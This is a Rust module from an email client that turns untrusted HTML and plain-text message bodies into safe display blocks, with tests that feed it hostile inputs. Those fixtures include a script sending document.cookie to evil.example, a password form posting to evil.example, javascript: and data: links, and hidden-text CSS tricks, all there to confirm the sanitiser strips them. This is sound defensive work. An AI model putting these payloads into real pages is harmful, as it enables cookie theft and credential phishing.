//! Untrusted message bodies -> [`RenderedBody`]. Owner: reader.
//!
//! This is the only place HTML from the network is interpreted, and it is
//! interpreted as *data*: the document is parsed into a DOM and walked with
//! an allow-list that produces text runs with a handful of style flags.
//! There is no path from here to a network request, a script, CSS, or a
//! file: remote images become placeholders (and are counted), tracking
//! pixels and hidden pre-header text vanish, and links survive only with an
//! `http:`, `https:` or `mailto:` target, to be opened solely when the user
//! asks. A small allow-list of inline style properties is *read* to keep
//! meaning (bold, struck-through prices, monospace columns, headlines, fine
//! print, buttons); it is never applied ([`css`]).
//!
//! * [`plain`]: plain text (reflow, lists, code, diffs, tables, quotes,
//!   signatures, Outlook history, labelled URLs)
//! * [`html`]: the HTML walk (tables, buttons, images, reply history)
//! * [`text`]: linkify and helpers shared by both

mod css;
mod html;
mod plain;
mod text;

pub use plain::plain_to_blocks;

use html5ever::tendril::{StrTendril, TendrilSink};
use rumomail_core::{BodyBlock, MessageBody, RenderOptions, RenderedBody};
use scraper::{Html, HtmlTreeSink};
use std::time::{Duration, Instant};

/// Bodies beyond this are truncated before parsing (protects the UI from
/// multi-megabyte HTML).
const MAX_INPUT_BYTES: usize = 2 * 1024 * 1024;
/// The HTML parser does work proportional to the number of open elements
/// for every tag, so nesting has to be bounded *while parsing*: the input
/// is fed in pieces of this size and the tree is checked after each one.
const PARSE_CHUNK_BYTES: usize = 1024;
/// A document nested deeper than this is not parsed any further; it is
/// shown as plain text instead (see [`html_to_text_fallback`]). Real mail
/// stays far below (nested layout tables reach a few dozen levels).
const MAX_PARSE_DEPTH: usize = 256;
/// Last line of defence for inputs the structural checks do not catch: a
/// parse that runs longer than this is abandoned for the text fallback.
/// Generous, because ordinary 2 MiB documents parse in well under 100 ms
/// (release) and the outcome should not depend on machine load.
const PARSE_TIME_BUDGET: Duration = if cfg!(debug_assertions) {
    Duration::from_secs(6)
} else {
    Duration::from_millis(1500)
};
const MAX_URL_LEN: usize = 2048;
const MAX_QUOTE_DEPTH: u8 = 8;

/// The plain-text form of a body: the `text/plain` part when there is one,
/// otherwise the sanitised conversion of the HTML part. Quoting in replies,
/// AI context and MCP bodies use this (R1 keeps them on the plain part);
/// the reader uses [`render_body_with`].
pub fn render_body(body: &MessageBody) -> RenderedBody {
    match (&body.plain, &body.html) {
        (Some(plain), _) if !plain.trim().is_empty() => plain_to_blocks(plain),
        (_, Some(html)) if !html.trim().is_empty() => html_to_blocks(html),
        _ => RenderedBody::default(),
    }
}

/// The text a reply quotes: the `text/plain` part as the sender wrote it
/// (its own line breaks and blank lines, not reflowed), unless it is a stub
/// next to a much fuller HTML part ("view this message in a browser"); then,
/// as for an HTML-only message, the readable text of the HTML part (the
/// blocks the reader's Readable view shows, a blank line between
/// paragraphs, line breaks kept). See [`rumomail_core::quote`].
pub fn quotable_text(body: &MessageBody) -> String {
    let plain = body.plain.as_deref().filter(|p| !p.trim().is_empty());
    let html = body.html.as_deref().filter(|h| !h.trim().is_empty());
    let from_html = |html: &str| rumomail_core::quote::readable_text(&html_to_blocks(html));
    let text = match (plain, html) {
        (Some(plain), Some(html)) => {
            let rendered = html_to_blocks(html);
            let plain_chars = plain
                .split_whitespace()
                .map(|w| w.chars().count())
                .sum::<usize>();
            let html_chars = text_chars(&rendered);
            if html_chars > 200 && plain_chars * 10 < html_chars {
                rumomail_core::quote::readable_text(&rendered)
            } else {
                plain.to_owned()
            }
        }
        (Some(plain), None) => plain.to_owned(),
        (None, Some(html)) => from_html(html),
        (None, None) => String::new(),
    };
    text.replace("\r\n", "\n").trim_end().to_owned()
}

/// **(R1)** The display form of a body. The HTML part wins (it keeps the
/// structure of newsletters, receipts and notifications) unless
/// `options.prefer_plain` is set or its conversion is degenerate: no text,
/// only images, the bounded parser gave up, or it holds far less text than
/// the plain part. Then the plain part is used, as by [`render_body`].
pub fn render_body_with(body: &MessageBody, options: &RenderOptions) -> RenderedBody {
    let plain = body.plain.as_deref().filter(|p| !p.trim().is_empty());
    let html = body.html.as_deref().filter(|h| !h.trim().is_empty());
    match (plain, html) {
        (Some(plain), Some(_)) if options.prefer_plain => plain_to_blocks(plain),
        (plain, Some(html)) => {
            let (rendered, fell_back) = html_to_blocks_checked(html);
            match plain {
                Some(plain) if fell_back || is_degenerate(&rendered, plain) => {
                    plain_to_blocks(plain)
                }
                _ => rendered,
            }
        }
        (Some(plain), None) => plain_to_blocks(plain),
        (None, None) => RenderedBody::default(),
    }
}

/// Visible characters of the text blocks of a body.
fn text_chars(body: &RenderedBody) -> usize {
    body.blocks
        .iter()
        .map(|block| match block.parts().1 {
            BodyBlock::Table(table) => table
                .rows
                .iter()
                .flatten()
                .chain(&table.header)
                .flat_map(|cell| &cell.spans)
                .map(|s| s.text.trim().chars().count())
                .sum(),
            BodyBlock::Button { label, .. } => label.chars().count(),
            BodyBlock::Preformatted { text } => text.trim().chars().count(),
            other => other
                .spans()
                .map(|spans| spans.iter().map(|s| s.text.trim().chars().count()).sum())
                .unwrap_or(0),
        })
        .sum()
}

/// An HTML conversion that would show less than the plain alternative.
fn is_degenerate(rendered: &RenderedBody, plain: &str) -> bool {
    let html_chars = text_chars(rendered);
    let plain_chars = plain
        .split_whitespace()
        .map(|w| w.chars().count())
        .sum::<usize>();
    html_chars == 0 || (plain_chars > 200 && html_chars * 10 < plain_chars)
}

/// Validate a link target. Only absolute `http:`, `https:` and `mailto:`
/// URLs survive (protocol-relative ones are treated as https); the result
/// is the normalised URL, so what is shown is what would be opened.
pub fn sanitize_url(raw: &str) -> Option<String> {
    // Browsers ignore tabs and line breaks inside URLs ("java\nscript:").
    let cleaned: String = raw
        .trim()
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    if cleaned.is_empty() || cleaned.len() > MAX_URL_LEN || cleaned.chars().any(char::is_control) {
        return None;
    }
    let candidate = if cleaned.starts_with("//") {
        format!("https:{cleaned}")
    } else {
        cleaned
    };
    let url = url::Url::parse(&candidate).ok()?;
    match url.scheme() {
        "http" | "https" => {
            url.host_str().filter(|h| !h.is_empty())?;
            Some(url.into())
        }
        "mailto" => sanitize_mailto(&url),
        _ => None,
    }
}

/// `mailto:` targets are handed to another program (the composer here, or
/// the system mail handler), so only the fields a link legitimately sets
/// survive: the recipients plus `to`, `cc`, `subject` and `body`. Anything
/// else (`bcc`, `attach`, `from`, arbitrary headers) is dropped.
fn sanitize_mailto(url: &url::Url) -> Option<String> {
    use percent_encoding::{NON_ALPHANUMERIC, percent_decode_str, utf8_percent_encode};
    let mut out = format!("mailto:{}", url.path());
    let mut first = true;
    // Not `query_pairs`: in a mailto URL "+" is a plus sign (RFC 6068).
    for pair in url.query().unwrap_or("").split('&') {
        let (key, value) = pair.split_once('=').unwrap_or((pair, ""));
        let key = percent_decode_str(key)
            .decode_utf8_lossy()
            .to_ascii_lowercase();
        if !matches!(key.as_str(), "to" | "cc" | "subject" | "body") {
            continue;
        }
        let value = percent_decode_str(value).decode_utf8_lossy();
        // A decoded line break in an address or subject would be a header
        // injection in whatever consumes the link.
        if key != "body" && value.chars().any(char::is_control) {
            continue;
        }
        out.push(if first { '?' } else { '&' });
        first = false;
        out.push_str(&key);
        out.push('=');
        out.extend(utf8_percent_encode(&value, NON_ALPHANUMERIC));
    }
    (out.len() <= MAX_URL_LEN).then_some(out)
}

fn clip(input: &str) -> &str {
    if input.len() <= MAX_INPUT_BYTES {
        return input;
    }
    let mut end = MAX_INPUT_BYTES;
    while !input.is_char_boundary(end) {
        end -= 1;
    }
    &input[..end]
}

/// Parse `html` with bounded work, or `None` when the document is built to
/// be expensive.
///
/// html5ever (like every spec-following HTML parser) walks its stack of open
/// elements for most tags, so its cost is *input size x nesting depth*:
/// 100,000 nested `<div>`s (1 MiB) take tens of seconds, and misnested
/// formatting tags are re-opened in every following block, which multiplies
/// the node count as well. Nothing in the size of the input bounds that, so
/// the parser is fed small pieces and the tree is inspected after each:
///
/// * the node created last sits deeper than [`MAX_PARSE_DEPTH`] (it is the
///   insertion point or next to it, so this tracks the open-element stack);
/// * more nodes exist than the bytes consumed could spell out (re-opened
///   formatting elements);
/// * [`PARSE_TIME_BUDGET`] ran out.
///
/// With the depth bounded, each piece costs at most
/// `PARSE_CHUNK_BYTES x (MAX_PARSE_DEPTH + PARSE_CHUNK_BYTES / 3)` steps, so
/// the whole parse is linear in the input.
fn parse_bounded(html: &str) -> Option<Html> {
    let mut parser = html5ever::driver::parse_document(
        HtmlTreeSink::new(Html::new_document()),
        Default::default(),
    );
    let started = Instant::now();
    let mut consumed = 0usize;
    while consumed < html.len() {
        let mut end = (consumed + PARSE_CHUNK_BYTES).min(html.len());
        while !html.is_char_boundary(end) {
            end += 1;
        }
        parser.process(StrTendril::from_slice(&html[consumed..end]));
        consumed = end;
        let overgrown = {
            let document = parser.tokenizer.sink.sink.0.borrow();
            let nodes = document.tree.nodes();
            // An element takes three bytes to write and a text node one,
            // and no two text nodes are adjacent: a document cannot name
            // more nodes than this itself.
            let too_many = nodes.len() > consumed + 64;
            let too_deep = nodes.clone().next_back().is_some_and(|node| {
                node.ancestors().take(MAX_PARSE_DEPTH + 1).count() > MAX_PARSE_DEPTH
            });
            too_many || too_deep
        };
        if overgrown || started.elapsed() > PARSE_TIME_BUDGET {
            return None;
        }
    }
    Some(parser.finish())
}

/// Elements whose content is not text to show (for the fallback below).
const FALLBACK_SKIPPED: [&str; 12] = [
    "script", "style", "head", "title", "textarea", "select", "svg", "math", "noscript",
    "template", "iframe", "object",
];

/// Index of the first `</name` in `haystack` (ASCII case-insensitive).
fn find_closing(haystack: &str, name: &str) -> Option<usize> {
    let bytes = haystack.as_bytes();
    let mut from = 0;
    while let Some(at) = haystack[from..].find("</").map(|i| i + from) {
        let tail = &bytes[at + 2..];
        if tail.len() >= name.len() && tail[..name.len()].eq_ignore_ascii_case(name.as_bytes()) {
            return Some(at);
        }
        from = at + 2;
    }
    None
}

/// The text of an HTML document without building a tree: tags are removed
/// in one pass (block-level ones become line breaks, scripts, styles and
/// form controls vanish with their content) and character references are
/// decoded. Strictly linear and independent of nesting; used when
/// [`parse_bounded`] gives up. Formatting, link targets hidden in
/// attributes and image placeholders are lost, which is the safe direction.
fn html_to_text_fallback(html: &str) -> String {
    let mut out = String::with_capacity(html.len() / 2);
    let mut rest = html;
    while let Some(lt) = rest.find('<') {
        out.push_str(&rest[..lt]);
        let tag = &rest[lt + 1..];
        if let Some(comment) = tag.strip_prefix("!--") {
            rest = comment.find("-->").map_or("", |end| &comment[end + 3..]);
            continue;
        }
        let closing = tag.starts_with('/');
        let name_start = usize::from(closing);
        if !tag[name_start..].starts_with(|c: char| c.is_ascii_alphabetic() || c == '!' || c == '?')
        {
            // "a < b": not a tag.
            out.push('<');
            rest = tag;
            continue;
        }
        let name_len = tag[name_start..]
            .find(|c: char| !c.is_ascii_alphanumeric())
            .unwrap_or(tag.len() - name_start);
        let name = tag[name_start..name_start + name_len].to_ascii_lowercase();
        let after = tag.find('>').map_or("", |end| &tag[end + 1..]);
        if !closing && FALLBACK_SKIPPED.contains(&name.as_str()) {
            rest = match find_closing(after, &name) {
                Some(at) => after[at..]
                    .find('>')
                    .map_or("", |end| &after[at + end + 1..]),
                None => "",
            };
            continue;
        }
        if name == "br" || html::is_block(&name) || matches!(name.as_str(), "td" | "th") {
            out.push('\n');
        }
        rest = after;
    }
    out.push_str(rest);
    let decoded = super::parse::decode_entities(&out);
    // Collapse the whitespace HTML would collapse; keep paragraph breaks.
    let mut text = String::with_capacity(decoded.len());
    let mut blank_lines = 0;
    for line in decoded.split('\n') {
        let line = line.split_whitespace().collect::<Vec<_>>().join(" ");
        if line.is_empty() {
            blank_lines += 1;
            continue;
        }
        if !text.is_empty() {
            text.push_str(if blank_lines > 0 { "\n\n" } else { "\n" });
        }
        blank_lines = 0;
        text.extend(
            line.chars()
                .filter(|c| !text::is_invisible(*c) && !c.is_control()),
        );
    }
    text
}

/// Sanitise an HTML body into display blocks. See the module docs for what
/// is dropped; nothing in the input can cause I/O, and the work is linear
/// in the size of the input: a document built to make the parser slow
/// (extreme nesting, see [`parse_bounded`]) is shown as its plain text.
pub fn html_to_blocks(html: &str) -> RenderedBody {
    html_to_blocks_checked(html).0
}

/// [`html_to_blocks`], and whether the text fallback was used.
fn html_to_blocks_checked(html: &str) -> (RenderedBody, bool) {
    let html = clip(html);
    let Some(document) = parse_bounded(html) else {
        tracing::debug!(
            bytes = html.len(),
            "HTML body too deeply nested; shown as text"
        );
        return (plain_to_blocks(&html_to_text_fallback(html)), true);
    };
    let mut builder = html::Builder::new();
    html::walk(
        document.tree.root(),
        &html::default_style(),
        0,
        &mut builder,
    );
    (html::tidy(builder.finish()), false)
}

#[cfg(test)]
mod tests {
    use super::*;
    use rumomail_core::{BlockAttrs, CellAlign, ImageSource, TextSpan};

    fn para(text: &str) -> BodyBlock {
        BodyBlock::Paragraph {
            spans: vec![TextSpan::plain(text)],
        }
    }

    /// Every link target a body exposes: text links, buttons, linked images
    /// and links inside table cells.
    fn all_links(body: &RenderedBody) -> Vec<String> {
        let mut out = Vec::new();
        for block in &body.blocks {
            match block.parts().1 {
                BodyBlock::Button { link, .. } => out.push(link.clone()),
                BodyBlock::Image(image) => out.extend(image.link.clone()),
                BodyBlock::Table(table) => out.extend(
                    table
                        .header
                        .iter()
                        .chain(table.rows.iter().flatten())
                        .flat_map(|c| &c.spans)
                        .filter_map(|s| s.link.clone()),
                ),
                other => {
                    if let Some(spans) = other.spans() {
                        out.extend(spans.iter().filter_map(|s| s.link.clone()));
                    }
                }
            }
        }
        out
    }

    fn plain_text(body: &RenderedBody) -> String {
        body.to_plain_text()
    }

    /// `(attributes, inner block)` of every block.
    fn parts(body: &RenderedBody) -> Vec<(BlockAttrs, &BodyBlock)> {
        body.blocks.iter().map(BodyBlock::parts).collect()
    }

    fn text_of(block: &BodyBlock) -> String {
        block.plain_text()
    }

    #[test]
    fn plain_text_paragraphs_quotes_and_links() {
        let body = plain_to_blocks(
            "Hi Bob,\r\nsee https://example.com/a(b). Thanks!\r\n\r\n\r\nOn Monday Ada wrote:\n> first line\n> second (ada@example.com)\n>> deeper\n> back\n\n-- \nAda\nwww.example.org",
        );
        assert_eq!(body.blocked_remote_images, 0);
        let p = parts(&body);
        assert_eq!(p.len(), 6, "{:#?}", body.blocks);
        assert_eq!(
            *p[0].1,
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hi Bob,\nsee "),
                    TextSpan {
                        text: "https://example.com/a(b)".into(),
                        link: Some("https://example.com/a(b)".into()),
                        ..Default::default()
                    },
                    TextSpan::plain(". Thanks!"),
                ]
            }
        );
        // The attribution line belongs to the history it introduces.
        assert_eq!(*p[1].1, para("On Monday Ada wrote:"));
        assert!(p[1].0.history);
        match p[2] {
            (attrs, BodyBlock::Quote { depth: 1, spans }) => {
                assert!(attrs.history);
                assert_eq!(spans[0].text, "first line\nsecond (");
                assert_eq!(spans[1].link.as_deref(), Some("mailto:ada@example.com"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(
            *p[3].1,
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        assert_eq!(
            *p[4].1,
            BodyBlock::Quote {
                depth: 1,
                spans: vec![TextSpan::plain("back")]
            }
        );
        // R10: the signature after "-- " is marked and muted.
        assert!(p[5].0.signature && p[5].0.muted);
        assert_eq!(
            all_links(&body).last().map(String::as_str),
            Some("https://www.example.org/")
        );
        assert_eq!(plain_to_blocks("   \n\n ").blocks, vec![]);
    }

    #[test]
    fn plain_text_never_produces_unsafe_links() {
        let body = plain_to_blocks(
            "click javascript:alert(1) or data:text/html,x or file:///etc/passwd or mailto:a@b.co",
        );
        assert_eq!(all_links(&body), vec!["mailto:a@b.co".to_string()]);
        // Collapsed labels never smuggle a scheme past the sanitiser.
        let body = plain_to_blocks("Open ( javascript:alert(1) ) or Docs ( https://ok.example/d )");
        assert_eq!(all_links(&body), vec!["https://ok.example/d".to_string()]);
    }

    #[test]
    fn plain_text_reflows_wrapped_prose_but_keeps_deliberate_breaks() {
        let body = plain_to_blocks(
            "Sounds good -- let's go with option B, but keep the fallback for the\nold Exchange server until March, when the licence runs out for good.\n\nThanks,\nAlex",
        );
        assert_eq!(
            text_of(&body.blocks[0]),
            "Sounds good -- let's go with option B, but keep the fallback for the old Exchange server until March, when the licence runs out for good."
        );
        assert_eq!(text_of(&body.blocks[1]), "Thanks,\nAlex");
        // An address keeps its lines.
        let body = plain_to_blocks("Alex Morgan\n12 Example Lane\nSpringfield");
        assert_eq!(
            text_of(&body.blocks[0]),
            "Alex Morgan\n12 Example Lane\nSpringfield"
        );
    }

    #[test]
    fn plain_text_detects_code_diffs_tables_rules_lists_and_headings() {
        let body = plain_to_blocks(
            "Something like this should do:\n\n    struct Cache {\n        width: f32,\n    }\n\n    impl Cache {}\n\nPatch below.\n\ndiff --git a/x.rs b/x.rs\nindex 3f1c2ab..9d0e771 100644\n--- a/x.rs\n+++ b/x.rs\n@@ -1,2 +1,3 @@\n-old\n+new\n context\n\n## JOBS\n\n  Company      Role              Where\n  ---------    --------------    -------\n  Northwind    Platform eng.     Remote\n  Fabrikam     SRE               Copenhagen\n\n=====================\n\n* first item\n* second item\n  continues here\n1. one\n2) two\n",
        );
        let p = parts(&body);
        let kinds: Vec<&str> = p
            .iter()
            .map(|(_, b)| match b {
                BodyBlock::Paragraph { .. } => "P",
                BodyBlock::Preformatted { .. } => "PRE",
                BodyBlock::Heading { .. } => "H",
                BodyBlock::Rule => "HR",
                BodyBlock::ListItem { .. } => "LI",
                _ => "?",
            })
            .collect();
        assert_eq!(
            kinds,
            [
                "P", "PRE", "P", "PRE", "H", "PRE", "HR", "LI", "LI", "LI", "LI"
            ],
            "{:#?}",
            body.blocks
        );
        assert_eq!(
            text_of(p[1].1),
            "struct Cache {\n    width: f32,\n}\n\nimpl Cache {}"
        );
        assert!(text_of(p[3].1).starts_with("diff --git") && text_of(p[3].1).ends_with(" context"));
        assert!(text_of(p[5].1).starts_with("Company"));
        assert_eq!(text_of(p[8].1), "second item continues here");
        assert!(matches!(
            p[9].1,
            BodyBlock::ListItem {
                ordinal: Some(1),
                ..
            }
        ));
        assert!(matches!(
            p[10].1,
            BodyBlock::ListItem {
                ordinal: Some(2),
                ..
            }
        ));
        // Sentences with double spaces are not tables.
        let prose = plain_to_blocks("This is one.  This is two.\nAnd this is three.  Four.");
        assert!(matches!(prose.blocks[0], BodyBlock::Paragraph { .. }));
    }

    #[test]
    fn plain_text_quotes_split_at_blank_lines_and_outlook_history_is_marked() {
        let body = plain_to_blocks("Reply.\n\n> para one\n>\n> para two\n");
        let p = parts(&body);
        assert_eq!(p.len(), 3);
        assert!(p[1].0.history && p[2].0.history);
        // R16: a top-posted Outlook reply without quote markers.
        let body = plain_to_blocks(
            "Approved.\n\nHenrik\n\nFrom: Alex Morgan <alex@northwind.example>\nSent: Wednesday, December 16, 2026 4:15 PM\nTo: Henrik\nSubject: Quote\n\nHi Henrik,\nplease approve.\n",
        );
        let p = parts(&body);
        assert!(!p[0].0.history && !p[1].0.history);
        assert!(p[2..].iter().all(|(a, _)| a.history), "{:#?}", body.blocks);
        let body =
            plain_to_blocks("Fine by me.\n\n-----Original Message-----\nFrom: x\n\nold text");
        let p = parts(&body);
        assert!(!p[0].0.history && p[1..].iter().all(|(a, _)| a.history));
    }

    #[test]
    fn plain_text_forwarded_headers_become_cards() {
        let body = plain_to_blocks(
            "FYI\n\n---------- Forwarded message ---------\nFrom: Jonas <jonas@northwind.example>\nDate: Tue, Dec 15, 2026\nSubject: Offsite\nTo: Alex <alex@northwind.example>\n\n\nHello Jonas,\nbooked.",
        );
        let p = parts(&body);
        match p[1].1 {
            BodyBlock::Forwarded(header) => {
                assert_eq!(header.from, "Jonas <jonas@northwind.example>");
                assert_eq!(header.subject.as_deref(), Some("Offsite"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(text_of(p[2].1), "Hello Jonas,\nbooked.");
        assert!(!p[2].0.history, "forwarded content is shown, not folded");
    }

    #[test]
    fn plain_text_links_labelled_wrapped_and_footnoted() {
        let body = plain_to_blocks(
            "5. Wrapped at 72:\nhttps://wiki.northwind.example/spaces/PLATFORM/pages/229384756/Mail+Migration+\nRunbook+2026+Cutover\n\nLike ( https://ex.example/like?t=1 ) · Share ( https://ex.example/s )\n\n**Big news** [1]\n\n[1] https://news.example/one\n\nUnsubscribe: https://terminal.example/u?e=x\n\nBare: northwind.example/onboarding",
        );
        let links = all_links(&body);
        assert!(links.contains(&"https://wiki.northwind.example/spaces/PLATFORM/pages/229384756/Mail+Migration+Runbook+2026+Cutover".to_owned()), "{links:?}");
        let labelled: Vec<(String, String)> = body
            .blocks
            .iter()
            .filter_map(|b| b.spans())
            .flatten()
            .filter_map(|s| s.link.clone().map(|l| (s.text.clone(), l)))
            .collect();
        assert!(labelled.contains(&("Like".into(), "https://ex.example/like?t=1".into())));
        assert!(labelled.contains(&("Share".into(), "https://ex.example/s".into())));
        assert!(labelled.contains(&("[1]".into(), "https://news.example/one".into())));
        assert!(labelled.contains(&(
            "Unsubscribe".into(),
            "https://terminal.example/u?e=x".into()
        )));
        assert!(labelled.contains(&(
            "northwind.example/onboarding".into(),
            "https://northwind.example/onboarding".into()
        )));
        let bold: Vec<&TextSpan> = body
            .blocks
            .iter()
            .filter_map(|b| b.spans())
            .flatten()
            .filter(|s| s.bold)
            .collect();
        assert_eq!(bold.len(), 1);
        assert_eq!(bold[0].text, "Big news");
    }

    #[test]
    fn html_structure_is_reduced_to_styled_blocks() {
        let body = html_to_blocks(
            r#"<html><head><title>T</title><style>p{color:red}</style></head><body>
            <h1>Weekly  <em>update</em></h1>
            <p>Hello <b>Bob</b>,<br>second&nbsp;line <a href="https://example.com/x">the docs</a>.</p>
            <ul><li>one</li><li>two <code>x = 1</code><ul><li>nested</li></ul></li></ul>
            <ol start="3"><li>three</li><li><s>four</s></li></ol>
            <hr>
            <pre>fn main() {
    println!("hi");
}</pre>
            <blockquote><p>quoted <u>text</u></p><blockquote>deeper</blockquote></blockquote>
            <table><tr><td>Total</td><td>$12.00</td></tr><tr><td>Tax</td><td>$1.00</td></tr></table>
            </body></html>"#,
        );
        let p = parts(&body);
        assert_eq!(
            *p[0].1,
            BodyBlock::Heading {
                level: 1,
                spans: vec![
                    TextSpan::plain("Weekly "),
                    TextSpan {
                        text: "update".into(),
                        italic: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            *p[1].1,
            BodyBlock::Paragraph {
                spans: vec![
                    TextSpan::plain("Hello "),
                    TextSpan {
                        text: "Bob".into(),
                        bold: true,
                        ..Default::default()
                    },
                    TextSpan::plain(",\nsecond line "),
                    TextSpan {
                        text: "the docs".into(),
                        link: Some("https://example.com/x".into()),
                        ..Default::default()
                    },
                    TextSpan::plain("."),
                ]
            }
        );
        assert_eq!(
            *p[2].1,
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![TextSpan::plain("one")]
            }
        );
        assert_eq!(
            *p[3].1,
            BodyBlock::ListItem {
                depth: 1,
                ordinal: None,
                spans: vec![
                    TextSpan::plain("two "),
                    TextSpan {
                        text: "x = 1".into(),
                        code: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            *p[4].1,
            BodyBlock::ListItem {
                depth: 2,
                ordinal: None,
                spans: vec![TextSpan::plain("nested")]
            }
        );
        assert_eq!(
            *p[5].1,
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(3),
                spans: vec![TextSpan::plain("three")]
            }
        );
        assert_eq!(
            *p[6].1,
            BodyBlock::ListItem {
                depth: 1,
                ordinal: Some(4),
                spans: vec![TextSpan {
                    text: "four".into(),
                    strikethrough: true,
                    ..Default::default()
                }]
            }
        );
        assert_eq!(*p[7].1, BodyBlock::Rule);
        assert_eq!(
            *p[8].1,
            BodyBlock::Preformatted {
                text: "fn main() {\n    println!(\"hi\");\n}".into()
            }
        );
        // R13: a blockquote without a reply marker is a pull-quote.
        assert!(p[9].0.pull_quote && !p[9].0.history);
        assert_eq!(
            *p[9].1,
            BodyBlock::Quote {
                depth: 1,
                spans: vec![
                    TextSpan::plain("quoted "),
                    TextSpan {
                        text: "text".into(),
                        underline: true,
                        ..Default::default()
                    }
                ]
            }
        );
        assert_eq!(
            *p[10].1,
            BodyBlock::Quote {
                depth: 2,
                spans: vec![TextSpan::plain("deeper")]
            }
        );
        // R4: a two-column table of short text rows is data.
        match p[11].1 {
            BodyBlock::Table(table) => {
                assert!(table.header.is_empty());
                assert_eq!(table.rows.len(), 2);
                assert_eq!(table.rows[1][1].spans[0].text, "$1.00");
                assert_eq!(table.align, vec![CellAlign::Start, CellAlign::End]);
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(p.len(), 12);
        assert_eq!(body.blocked_remote_images, 0);
    }

    #[test]
    fn active_and_hidden_content_is_dropped() {
        let body = html_to_blocks(
            r#"<p>Visible</p>
            <script>document.location='https://evil.example/'+document.cookie</script>
            <style>@import url(https://evil.example/x.css);</style>
            <iframe src="https://evil.example/frame">frame text</iframe>
            <object data="https://evil.example/o.swf">object text</object>
            <embed src="https://evil.example/e">
            <form action="https://evil.example/steal"><input name="pw" value="x">Enter password<button>Go</button></form>
            <svg><script>alert(1)</script><text>svg text</text></svg>
            <noscript>noscript text</noscript>
            <div style="display:none">preheader padding</div>
            <span style="font-size: 0px">zero size</span>
            <div hidden>hidden attr</div>
            <!-- comment text --><!--[if mso]>mso text<![endif]-->
            <p onclick="alert(1)" style="background:url(https://evil.example/bg.png)">After</p>
            <a href="javascript:alert(1)">js link</a>
            <a href="data:text/html;base64,PHNjcmlwdD4=">data link</a>
            <a href="vbscript:x">vb</a> <a href="  JAVA&#x09;SCRIPT:alert(1)">tab</a>"#,
        );
        let text = body.to_plain_text();
        assert!(text.contains("Visible") && text.contains("After"), "{text}");
        for gone in [
            "evil",
            "cookie",
            "import",
            "frame text",
            "object text",
            "password",
            "Go",
            "svg text",
            "noscript",
            "preheader",
            "zero size",
            "hidden attr",
            "comment",
            "mso",
            "alert",
        ] {
            assert!(!text.contains(gone), "{gone:?} leaked into {text:?}");
        }
        // The link texts stay readable but none of them is a link.
        assert!(text.contains("js link") && text.contains("data link"));
        assert_eq!(all_links(&body), Vec::<String>::new());
        let serialized = serde_json::to_string(&body).unwrap();
        assert!(!serialized.contains("javascript") && !serialized.contains("evil.example"));
        assert_eq!(body.blocked_remote_images, 0);
    }

    /// Sanitiser guarantees for the round-4 features: buttons, linked
    /// images, tables and styles never carry an unsafe target, a script or
    /// a remote load; CSS tricks still hide nothing the user should see.
    #[test]
    fn round4_structure_keeps_the_sanitiser_guarantees() {
        let body = html_to_blocks(
            r#"<table><tr><td style="background:#000;border-radius:4px;padding:8px"><a href="javascript:alert(1)">Pay now</a></td></tr></table>
            <a href="javascript:alert(2)" style="background:#111;padding:8px;display:inline-block">Confirm</a>
            <a href="data:text/html,x"><img src="https://img.example/banner.png" alt="Banner" width="600" height="200"></a>
            <a href="vbscript:x"><img src="https://img.example/fb.png" alt="Facebook" width="24" height="24"></a>
            <table border="1"><tr><th>A</th><th>B</th></tr><tr><td><a href="javascript:x">cell</a></td><td><script>alert(3)</script>2</td></tr></table>
            <img src="javascript:alert(4)" alt="js image">
            <img src="data:image/png;base64,AAAA" alt="inline data">
            <img src="file:///etc/passwd" alt="file image">
            <p style="background-image:url(https://track.example/p.gif);behavior:url(x.htc);-moz-binding:url(https://evil.example/x.xml)">Styled</p>
            <span style="position:absolute;left:-10000px">off-screen secret</span>
            <span style="color:transparent">transparent secret</span>
            <div style="max-height:0;overflow:hidden">collapsed secret</div>
            <p style="text-indent:-9999px">indented secret</p>
            <div style="opacity:0">invisible secret</div>
            <span style="font-size:1px">tiny secret</span>
            <p>Visible text</p>"#,
        );
        let text = body.to_plain_text();
        assert!(
            text.contains("Visible text") && text.contains("Styled"),
            "{text}"
        );
        for gone in ["alert", "secret"] {
            assert!(!text.contains(gone), "{gone:?} leaked into {text:?}");
        }
        // No unsafe target anywhere: buttons fall back to text, images keep
        // no link, cells keep their text.
        for link in all_links(&body) {
            assert!(
                link.starts_with("https://") || link.starts_with("mailto:"),
                "{link}"
            );
        }
        assert!(
            !body
                .blocks
                .iter()
                .any(|b| matches!(b.parts().1, BodyBlock::Button { .. }))
        );
        let json = serde_json::to_string(&body).unwrap();
        for leaked in [
            "javascript",
            "vbscript",
            "data:",
            "file:",
            "track.example",
            "evil.example",
            ".htc",
        ] {
            assert!(!json.contains(leaked), "{leaked} in {json}");
        }
        // Images are described, never fetched: only http(s) sources are
        // kept (as "remote", counted), anything else has no source.
        for block in &body.blocks {
            if let BodyBlock::Image(image) = block.parts().1 {
                match &image.source {
                    ImageSource::Remote { url } => assert!(url.starts_with("https://")),
                    ImageSource::Unknown => {}
                    ImageSource::Inline { .. } => panic!("no cid image here"),
                }
            }
        }
        assert_eq!(body.blocked_remote_images, 2);
    }

    #[test]
    fn images_keep_links_icons_read_as_text_and_pixels_vanish() {
        let body = html_to_blocks(
            r#"<p>Hi</p>
            <img src="https://tracker.example/open.gif?id=42" width="1" height="1">
            <a href="https://shop.example/sale"><img src="http://cdn.example/banner.png" alt="Spring   sale" width="600" height="300"></a>
            <img src="//cdn.example/spacer.gif">
            <img src="cid:logo123" alt="Company logo">
            <img src="cid:<chart@x>" width="400" height="200">
            <img src="data:image/png;base64,AAAA">
            <p><a href="https://facebook.example/l"><img src="https://i.example/fb.png" width="24" height="24" alt="Facebook"></a>&nbsp;<a href="https://instagram.example/l"><img src="https://i.example/ig.png" width="24" height="24" alt="Instagram"></a></p>
            <p>Bye</p>"#,
        );
